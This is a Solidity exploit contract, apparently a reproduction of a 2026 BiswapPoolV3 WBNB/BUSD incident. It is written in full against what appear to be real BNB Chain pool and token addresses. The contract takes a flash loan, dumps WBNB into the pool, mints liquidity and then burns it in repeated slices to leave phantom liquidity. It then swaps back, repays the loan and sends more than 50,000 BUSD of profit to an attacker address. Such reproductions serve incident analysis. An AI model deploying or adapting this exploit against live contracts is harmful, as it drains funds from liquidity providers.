// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

// Playground reproduction of the 2026-11 BiswapPoolV3 WBNB/BUSD incident.
// Same calls as the Foundry suite, without the 10_000-wei BUSD seed: the dump
// swap pays BUSD to this contract before the mint, and that balance funds it.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IBiswapPoolV3 {
    function state()
        external
        view
        returns (
            uint160 sqrtPrice_96,
            int24 currentPoint,
            uint16 observationCurrentIndex,
            uint16 observationQueueLen,
            uint16 observationNextQueueLen,
            bool locked,
            uint240 feeTimesL,
            uint16 fee,
            uint128 liquidity,
            uint128 liquidityX
        );
    function mint(address recipient, int24 leftPt, int24 rightPt, uint128 liquidDelta, bytes calldata data)
        external
        returns (uint256 amountX, uint256 amountY);
    function burn(int24 leftPt, int24 rightPt, uint128 liquidDelta)
        external
        returns (uint256 amountX, uint256 amountY);
    function swapX2Y(address recipient, uint128 amount, int24 lowPt, bytes calldata data)
        external
        returns (uint256 amountX, uint256 amountY, uint128 accFee);
    function swapY2X(address recipient, uint128 amount, int24 highPt, bytes calldata data)
        external
        returns (uint256 amountX, uint256 amountY, uint128 accFee);
}

interface IPancakeV3PoolFlash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPancakeV2Pair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant BUSD = IERC20(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
    IBiswapPoolV3 constant POOL = IBiswapPoolV3(0xc83F96f87f586A858a14C89e16434460BAc0B643);
    IPancakeV3PoolFlash constant FLASH = IPancakeV3PoolFlash(0x172fcD41E0913e95784454622d1c3724f546f849);
    IPancakeV2Pair constant PCS_WBNB_BUSD = IPancakeV2Pair(0x58F876857a02D6762E0101bb5C46A8c1ED44Dc16);

    uint256 constant BORROW = 11_283 ether;
    int24 constant LEFT_PT = -400_050;
    int24 constant RIGHT_PT = -400_000;
    int24 constant DUMP_LOW_PT = -400_001;
    uint128 constant MINT_LIQUIDITY = 4_847_000_000;
    uint128 constant BURN_SLICE = 484_700_000;
    uint256 constant BURN_COUNT = 10;

    uint256 flashOwed;

    function run() external {
        FLASH.flash(address(this), 0, BORROW, "");
        uint256 profit = BUSD.balanceOf(address(this));
        require(profit > 50_000 ether, "profit");
        require(BUSD.transfer(ATTACKER, profit), "pay");
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        require(msg.sender == address(FLASH), "flash sender");
        flashOwed = BORROW + fee1;

        POOL.swapX2Y(address(this), uint128(BORROW), DUMP_LOW_PT, "");
        POOL.mint(address(this), LEFT_PT, RIGHT_PT, MINT_LIQUIDITY, "");
        for (uint256 i = 0; i < BURN_COUNT; i++) {
            POOL.burn(LEFT_PT, RIGHT_PT, BURN_SLICE);
        }
        (,,,,,,,, uint128 liqAfterBurns,) = POOL.state();
        require(liqAfterBurns == MINT_LIQUIDITY, "phantom");

        POOL.swapY2X(address(this), uint128(BUSD.balanceOf(address(this))), -394_508, "");

        uint256 have = WBNB.balanceOf(address(this));
        if (have < flashOwed) {
            _buyWbnbWithBusd(flashOwed - have);
        }
        require(WBNB.transfer(address(FLASH), flashOwed), "repay");
    }

    function swapX2YCallback(uint256 x, uint256, bytes calldata) external {
        require(msg.sender == address(POOL), "x2y sender");
        if (x > 0) require(WBNB.transfer(address(POOL), x), "x");
    }

    function swapY2XCallback(uint256, uint256 y, bytes calldata) external {
        require(msg.sender == address(POOL), "y2x sender");
        if (y > 0) require(BUSD.transfer(address(POOL), y), "y");
    }

    function mintDepositCallback(uint256 x, uint256 y, bytes calldata) external {
        require(msg.sender == address(POOL), "mint sender");
        if (x > 0) require(WBNB.transfer(address(POOL), x), "mx");
        if (y > 0) require(BUSD.transfer(address(POOL), y), "my");
    }

    function _buyWbnbWithBusd(uint256 wbnbOut) internal {
        (uint112 r0, uint112 r1,) = PCS_WBNB_BUSD.getReserves();
        uint256 amountInBusd = (uint256(r1) * wbnbOut * 10_000) / ((uint256(r0) - wbnbOut) * 9_975) + 1;
        require(BUSD.transfer(address(PCS_WBNB_BUSD), amountInBusd), "in");
        PCS_WBNB_BUSD.swap(wbnbOut, 0, address(this), "");
    }
}
